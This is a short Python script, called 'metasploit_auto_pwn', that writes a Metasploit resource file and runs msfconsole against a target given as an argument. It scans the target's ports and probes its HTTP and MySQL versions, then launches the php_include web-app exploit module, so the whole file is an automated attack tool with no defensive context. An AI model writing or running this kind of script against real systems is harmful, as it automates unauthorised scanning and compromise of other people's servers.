import os

def metasploit_auto_pwn(target):
    # Create automated metasploit resource file
    rc_file = f"""
    use auxiliary/scanner/portscan/tcp
    set RHOSTS {target}
    run
    
    use auxiliary/scanner/http/http_version  
    set RHOSTS {target}
    run
    
    use auxiliary/scanner/mysql/mysql_version
    set RHOSTS {target}
    run
    
    use exploit/unix/webapp/php_include
    set RHOST {target}
    exploit
    """
    
    with open('/tmp/auto_pwn.rc', 'w') as f:
        f.write(rc_file)
    
    # Execute the fucking automation
    os.system(f"msfconsole -r /tmp/auto_pwn.rc")